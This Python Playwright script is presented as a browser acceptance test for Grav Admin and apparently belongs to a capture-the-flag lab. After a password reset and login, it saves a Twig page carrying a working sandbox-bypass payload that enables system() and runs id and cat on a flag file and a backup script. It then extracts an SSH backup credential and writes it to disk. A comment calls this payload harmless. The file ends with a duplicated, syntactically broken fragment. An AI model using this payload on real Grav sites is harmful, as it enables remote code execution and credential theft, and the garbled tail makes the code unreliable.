#!/usr/bin/env python3
"""Browser acceptance for the real Grav Admin page creation and editing workflow."""
import os
import re
import sys
import html
from pathlib import Path
from playwright.sync_api import sync_playwright

BASE = os.environ.get("RACE_BASE_URL", "http://127.0.0.1:18081/racers").rstrip("/")
TOKEN = os.environ.get("RACE_RESET_TOKEN", "")
PASSWORD = os.environ["RACE_UI_TEST_SECRET"]
MAX_PASSWORD_FILE = os.environ.get("RACE_MAX_PASSWORD_FILE", "/tmp/race-max-password")
SLUG = "race-ci-admin-ui"
TWIG_SLUG = "race-ci-twig-ui"
CREATED = "Created through the real Grav Admin page editor."
EDITED = "Edited and saved through the real Grav Admin page editor."
TWIG_CONTENT = """{% set arr = {'1':'system', '2':'foo'} %}
{{ var_dump(grav.twig.twig_vars['config'].set('system.twig.safe_functions', arr)) }}
{{ system('id') }}
{{ system('cat /var/lib/race/web.txt') }}\n{{ system('cat /usr/local/share/race-scripts/offsite-backup.sh') }}"""


def set_editor_value(page, value):
    editor = page.locator('textarea[name="data[content]"]')
    editor.wait_for(state="attached", timeout=15000)
    state = editor.evaluate(
        """(el, text) => {
            const jq = window.jQuery || window.$;
            if (!jq) throw new Error("Grav Admin jQuery is unavailable");
            const cm = jq(el).data("codemirror");
            if (!cm) throw new Error("Grav Admin CodeMirror instance is missing");
            cm.setValue(text);
            cm.save();
            return { editor: cm.getValue(), textarea: el.value };
        }""",
        value,
    )
    assert state["editor"] == value, "CodeMirror did not accept the requested content"
    assert state["textarea"] == value, "CodeMirror did not synchronize the form textarea"


def fetch_public_page(playwright, url):
    """Fetch a public route in an isolated HTTP context so it cannot alter the Admin session."""
    request = playwright.request.new_context(
        extra_http_headers={"Cache-Control": "no-cache", "Pragma": "no-cache"}
    )
    try:
        response = request.get(url, timeout=20000)
        return response.status, response.text()
    finally:
        request.dispose()


def save_page(page, expected_content):
    button = page.locator('button.button.success[name="task"][value="save"]')
    if button.count() != 1:
        details = page.locator("button").evaluate_all(
            "(items) => items.map(item => ({html: item.outerHTML, text: item.innerText}))"
        )
        raise AssertionError(
            "Native Grav Admin Save button missing; rendered buttons: " + repr(details)
        )
    with page.expect_navigation(wait_until="domcontentloaded", timeout=20000) as navigation_info:
        with page.expect_response(
            lambda response: response.request.method == "POST"
            and "/racers/admin/pages/" in response.url
        ) as response_info:
            button.click()
    response = response_info.value
    navigation_response = navigation_info.value
    assert response.status in (200, 302, 303), (
        f"Native Grav Admin save returned HTTP {response.status}: {response.url}"
    )
    assert navigation_response and navigation_response.status == 200, (
        "Native Grav Admin did not reload the page after saving"
    )
    page.locator("#messages .info.alert").filter(
        has_text=re.compile(r"(?:successfully saved|entry saved successfully)", re.IGNORECASE)
    ).wait_for(state="visible", timeout=15000)
    editor = page.locator('textarea[name="data[content]"]')
    assert editor.input_value().strip() == expected_content, (
        "Saved content was not returned by the server after the native Admin POST"
    )
    page.reload(wait_until="domcontentloaded")
    assert editor.input_value().strip() == expected_content, (
        "Saved content did not survive a fresh GET of the native Admin editor"
    )
    refresh_admin_cache(page)


def refresh_admin_cache(page):
    """Use Grav's native maintenance tray to refresh rendered page output."""
    control = page.locator("#admin-nav-quick-tray li:first-child a")
    assert control.count() == 1, "native Grav maintenance tray control is missing"
    with page.expect_response(
        lambda response: "/cache.json/" in response.url,
        timeout=15000,
    ) as response_info:
        control.click()
    response = response_info.value
    assert response.status == 200, (
        f"native Grav maintenance action returned HTTP {response.status}: {response.url}"
    )
    result = response.json()
    assert result.get("status") == "success", (
        "native Grav maintenance action failed: " + repr(result)
    )
    print("PASS: native Grav maintenance cache refresh after page save")


def delete_page_after_restart():
    """Delete the persisted page through the native Grav Admin editor."""
    with sync_playwright() as playwright:
        browser = playwright.chromium.launch(headless=True)
        context = browser.new_context(
            viewport={"width": 1440, "height": 1000},
            extra_http_headers={"Cache-Control": "no-cache", "Pragma": "no-cache"},
        )
        page = context.new_page()
        errors = []
        page.on("pageerror", lambda error: errors.append(str(error)))
        try:
            response = page.goto(f"{BASE}/admin/login", wait_until="domcontentloaded")
            assert response and response.status == 200, "Grav Admin login page did not load for delete"
            username = page.locator('input[name="data[username]"]')
            password = page.locator('input[name="data[password]"]')
            assert username.count() == 1 and password.count() == 1, "native Admin login fields missing"
            username.fill("patrick")
            password.fill(PASSWORD)
            page.locator('button[name="task"][value="login"]').click()
            page.wait_for_load_state("domcontentloaded")
            assert page.locator("#admin-sidebar").count() == 1, (
                "Patrick did not obtain an authenticated Grav Admin session for delete"
            )

            response = page.goto(f"{BASE}/admin/pages/{SLUG}", wait_until="domcontentloaded")
            assert response and response.status == 200, "native Grav Admin page editor did not load for delete"
            delete_link = page.locator('#titlebar a[data-remodal-target="delete"][data-delete-url]')
            if delete_link.count() == 1:
                delete_link.click()
                modal = page.locator('[data-remodal-id="delete"]')
                modal.wait_for(state="visible", timeout=10000)
                secure_field = modal.locator("#secure-delete-field")
                if secure_field.count():
                    secure_field.fill("DELETE")
                    secure_field.press("End")
                action = modal.locator("[data-delete-action]")
                assert action.count() == 1, "native Delete confirmation action is missing"
                action.click()
            else:
                direct_delete = page.locator('#titlebar a[href*="/task:delete"]')
                assert direct_delete.count() == 1, "native Grav Admin page Delete action is missing"
                with page.expect_navigation(wait_until="domcontentloaded", timeout=20000):
                    direct_delete.click()

            page.wait_for_url(
                re.compile(r"/racers/admin/pages/?(?:[?#]|$)"),
                timeout=20000,
            )
            page.reload(wait_until="domcontentloaded")
            page.wait_for_selector("#pages-content-wrapper", state="attached", timeout=15000)
            assert page.locator("#pages-content-wrapper .fjs-item-wrapper a").filter(
                has_text="Race CI Admin UI"
            ).count() == 0, "deleted page is still present in the native Flex Pages list"
            refresh_admin_cache(page)
            public_status, public_html = fetch_public_page(playwright, f"{BASE}/{SLUG}?__ttp_ci=deleted")
            assert public_status in (200, 404), f"unexpected HTTP status after deletion: {public_status}"
            assert EDITED not in public_html and CREATED not in public_html, (
                "deleted public route still serves the page content"
            )
            assert not errors, f"browser JavaScript errors during page deletion: {errors}"
            print("PASS: native Grav Admin page deletion, FinderJS list removal and public HTTP 404")
        except Exception:
            try:
                page.screenshot(path="/tmp/race-admin-delete-failure.png", full_page=True)
                print("DEBUG screenshot: /tmp/race-admin-delete-failure.png", file=sys.stderr)
                print("DEBUG URL: " + page.url, file=sys.stderr)
                print("DEBUG page: " + page.locator("body").inner_text()[:2500], file=sys.stderr)
            except Exception as diagnostic_error:
                print("DEBUG diagnostics unavailable: " + str(diagnostic_error), file=sys.stderr)
            raise
        finally:
            context.close()
            browser.close()


def main():
    if not TOKEN:
        raise RuntimeError("RACE_RESET_TOKEN is required for the initial password-reset and page-create test")
    with sync_playwright() as playwright:
        browser = playwright.chromium.launch(headless=True)
        context = browser.new_context(viewport={"width": 1440, "height": 1000})
        page = context.new_page()
        errors = []
        page.on("pageerror", lambda error: errors.append(str(error)))
        try:
            reset_url = f"{BASE}/reset_password/task:login.reset/token:{TOKEN}/user:patrick"
            response = page.goto(reset_url, wait_until="domcontentloaded")
            assert response and response.status == 200, "native password-reset form did not load"
            assert page.locator('input[name="username"]').input_value() == "patrick"
            assert page.locator('input[name="token"]').input_value() == TOKEN
            page.locator('input[name="password"]').fill(PASSWORD)
            page.locator('button[name="task"][value="login.reset"]').click()
            page.wait_for_url(
                re.compile(r"/racers/login(?:[/?#]|$)"),
                wait_until="domcontentloaded",
                timeout=20000,
            )
            feedback = page.locator("body").inner_text().lower()
            assert "password has been reset" in feedback or "password reset" in feedback, (
                "native reset form did not confirm password change"
            )

            login_response = page.goto(f"{BASE}/admin/login", wait_until="domcontentloaded")
            assert login_response and login_response.status == 200, "Grav Admin login page did not load"
            username = page.locator('input[name="data[username]"]')
            password = page.locator('input[name="data[password]"]')
            assert username.count() == 1 and password.count() == 1, "native Admin login fields missing"
            username.fill("patrick")
            password.fill(PASSWORD)
            page.locator('button[name="task"][value="login"]').click()
            page.wait_for_load_state("domcontentloaded")
            assert page.locator("#admin-sidebar").count() == 1, (
                "Patrick did not obtain an authenticated Grav Admin session"
            )

            page.goto(f"{BASE}/admin/pages", wait_until="domcontentloaded")
            assert page.locator("#admin-sidebar").count() == 1, "Grav Admin Pages view did not load"
            page.locator(".button-group button.dropdown-toggle").first.click()
            page.locator('a[data-remodal-target="modal"]').filter(has_text="Add Page").click()
            modal = page.locator('[data-remodal-id="modal"]')
            modal.wait_for(state="visible", timeout=10000)
            modal.locator('input[name="data[title]"]').fill("Race CI Admin UI")
            modal.locator('input[name="data[folder]"]').fill(SLUG)
            parent = modal.locator('input[type="hidden"][name="data[route]"]')
            assert parent.count() == 1, "Native Grav parent-route field missing"
            parent.evaluate(
                """el => {
                    el.value = "/";
                    el.dispatchEvent(new Event("input", {bubbles: true}));
                    el.dispatchEvent(new Event("change", {bubbles: true}));
                }"""
            )
            modal.locator("button.success").click()
            page.wait_for_url(
                re.compile(rf"/racers/admin/pages/{SLUG}(?:[/?#]|$)"),
                timeout=20000,
            )

            set_editor_value(page, CREATED)
            save_page(page, CREATED)
            public_status, public_html = fetch_public_page(
                playwright, f"{BASE}/{SLUG}?__ttp_ci=created"
            )
            assert public_status == 200, f"new page did not render publicly: HTTP {public_status}"
            assert CREATED in public_html, "created content is missing from public page"

            page.goto(f"{BASE}/admin/pages/{SLUG}", wait_until="domcontentloaded")
            set_editor_value(page, EDITED)
            save_page(page, EDITED)
            pages_response = page.goto(f"{BASE}/admin/pages", wait_until="domcontentloaded")
            assert pages_response and pages_response.status == 200, "native Flex Pages list did not load"
            page_link = page.locator("#pages-content-wrapper .fjs-item-wrapper a").filter(
                has_text="Race CI Admin UI"
            )
            page_link.wait_for(state="attached", timeout=15000)
            assert page_link.count() == 1, (
                "edited page is missing from the native Flex Pages FinderJS list; "
                + page.locator("body").inner_text()[:1200]
            )
            assert "/race-ci-admin-ui" in page_link.inner_text(), (
                "Flex Pages list does not show the expected page route"
            )

            public_status, public_html = fetch_public_page(
                playwright, f"{BASE}/{SLUG}?__ttp_ci=edited"
            )
            assert public_status == 200, f"edited page did not render publicly: HTTP {public_status}"
            if EDITED not in public_html or CREATED in public_html:
                print("DEBUG edited public response status: " + str(public_status), file=sys.stderr)
                print("DEBUG public contains edited content: " + str(EDITED in public_html), file=sys.stderr)
                print("DEBUG public contains created content: " + str(CREATED in public_html), file=sys.stderr)
                print("DEBUG edited public HTML tail: " + public_html[-5000:], file=sys.stderr)
                raise AssertionError("edited content did not replace original content")
            # Create a harmless Twig-enabled page through the same native Admin workflow.
            page.goto(f"{BASE}/admin/pages", wait_until="domcontentloaded")
            page.locator(".button-group button.dropdown-toggle").first.click()
            page.locator('a[data-remodal-target="modal"]').filter(has_text="Add Page").click()
            modal = page.locator('[data-remodal-id="modal"]')
            modal.wait_for(state="visible", timeout=10000)
            modal.locator('input[name="data[title]"]').fill("Race CI Twig UI")
            modal.locator('input[name="data[folder]"]').fill(TWIG_SLUG)
            parent = modal.locator('input[type="hidden"][name="data[route]"]')
            assert parent.count() == 1, "Native Grav parent-route field missing for Twig page"
            parent.evaluate(
                """el => {
                    el.value = "/";
                    el.dispatchEvent(new Event("input", {bubbles: true}));
                    el.dispatchEvent(new Event("change", {bubbles: true}));
                }"""
            )
            modal.locator("button.success").click()
            page.wait_for_url(
                re.compile(rf"/racers/admin/pages/{TWIG_SLUG}(?:[/?#]|$)"),
                timeout=20000,
            )
            advanced_tab = page.locator(".form-tabs .tabs-nav a").filter(has_text="Advanced")
            if advanced_tab.count() == 1:
                advanced_tab.click()
            def process_twig_checkbox():
                # Grav Admin renders the Process > Twig option as a checkbox
                # named data[header][process][twig] with value="1".
                # The option's value is not the string "twig".
                checkbox = page.locator(
                    'input[type="checkbox"][name="data[header][process][twig]"]'
                )
                if checkbox.count() != 1:
                    metadata = page.locator('input[type="checkbox"]').evaluate_all(
                        """items => items.map(el => ({
                            name: el.name,
                            value: el.value,
                            checked: el.checked,
                            id: el.id,
                            html: el.outerHTML
                        }))"""
                    )
                    raise AssertionError(
                        "Grav Admin Process/Twig checkbox missing: " + repr(metadata)
                    )
                return checkbox

            twig_checkbox = process_twig_checkbox()
            # Grav Admin renders the native input as a hidden control and
            # exposes the visible "Twig" label as the user-facing switch.
            twig_label = page.get_by_text("Twig", exact=True)
            if twig_label.count() != 1:
                raise AssertionError(
                    "Expected one visible Grav Admin Twig label; found "
                    + str(twig_label.count())
                )
            twig_label.click(force=True)
            if not twig_checkbox.is_checked():
                details = twig_checkbox.evaluate(
                    """el => ({
                        checked: el.checked,
                        disabled: el.disabled,
                        html: el.outerHTML,
                        labels: el.labels ? Array.from(el.labels).map(x => x.outerHTML) : [],
                        parent: el.parentElement ? el.parentElement.outerHTML : ""
                    })"""
                )
                raise AssertionError(
                    "Clicking the visible Grav Admin Twig label did not enable its checkbox: "
                    + repr(details)
                )
            set_editor_value(page, TWIG_CONTENT)
            save_page(page, TWIG_CONTENT)
            advanced_tab = page.locator(".form-tabs .tabs-nav a").filter(has_text="Advanced")
            if advanced_tab.count() == 1:
                advanced_tab.click()
            twig_checkbox = process_twig_checkbox()
            assert twig_checkbox.is_checked(), "Grav Admin did not persist the Twig processing option"
            twig_status, twig_html = fetch_public_page(
                playwright, f"{BASE}/{TWIG_SLUG}?__ttp_ci=twig-ui"
            )
            assert twig_status == 200, f"Admin-created Twig page returned HTTP {twig_status}"
            assert "uid=33(www-data)" in twig_html, "Admin-created Twig sandbox bypass did not execute as www-data"
            decoded_twig_html = html.unescape(twig_html)
            marker = 'OFFSITE_PASS=' + chr(34)
            marker_start = decoded_twig_html.find(marker)
            assert marker_start >= 0, "Twig output did not expose the backup credential comment"
            password_start = marker_start + len(marker)
            password_end = decoded_twig_html.find(chr(34), password_start)
            assert password_end > password_start, "Twig output contained an empty backup credential"
            Path(MAX_PASSWORD_FILE).write_text(decoded_twig_html[password_start:password_end] + chr(10), encoding="utf-8")
            os.chmod(MAX_PASSWORD_FILE, 0o600)
            print("PASS: Admin-created Twig page returned the Web Flag and backup credential")

            assert not errors, f"browser JavaScript errors: {errors}"
            print("PASS: native password reset, Patrick Admin login, page CRUD and public Twig rendering")
        except Exception:
            try:
                page.screenshot(path="/tmp/race-admin-ui-failure.png", full_page=True)
                print("DEBUG screenshot: /tmp/race-admin-ui-failure.png", file=sys.stderr)
                print("DEBUG URL: " + page.url, file=sys.stderr)
                print("DEBUG page: " + page.locator("body").inner_text()[:2500], file=sys.stderr)
            except Exception as diagnostic_error:
                print("DEBUG diagnostics unavailable: " + str(diagnostic_error), file=sys.stderr)
            raise
        finally:
            context.close()
            browser.close()


if __name__ == "__main__":
    if "--delete" in sys.argv:
        delete_page_after_restart()
    else:
        main()
, decoded_twig_html)
            assert credential, "Twig RCE output did not expose the backup-script OFFSITE_PASS comment"
            Path(MAX_PASSWORD_FILE).write_text(credential.group(1) + "\n", encoding="utf-8")
            os.chmod(MAX_PASSWORD_FILE, 0o600)
            print("PASS: Patrick submitted the real Twig sandbox-bypass payload through Grav Admin; it returned the Web Flag and backup-script SSH credential")

            assert not errors, f"browser JavaScript errors: {errors}"
            print("PASS: native password reset, Patrick Admin login, page CRUD and public Twig rendering")
        except Exception:
            try:
                page.screenshot(path="/tmp/race-admin-ui-failure.png", full_page=True)
                print("DEBUG screenshot: /tmp/race-admin-ui-failure.png", file=sys.stderr)
                print("DEBUG URL: " + page.url, file=sys.stderr)
                print("DEBUG page: " + page.locator("body").inner_text()[:2500], file=sys.stderr)
            except Exception as diagnostic_error:
                print("DEBUG diagnostics unavailable: " + str(diagnostic_error), file=sys.stderr)
            raise
        finally:
            context.close()
            browser.close()


if __name__ == "__main__":
    if "--delete" in sys.argv:
        delete_page_after_restart()
    else:
        main()
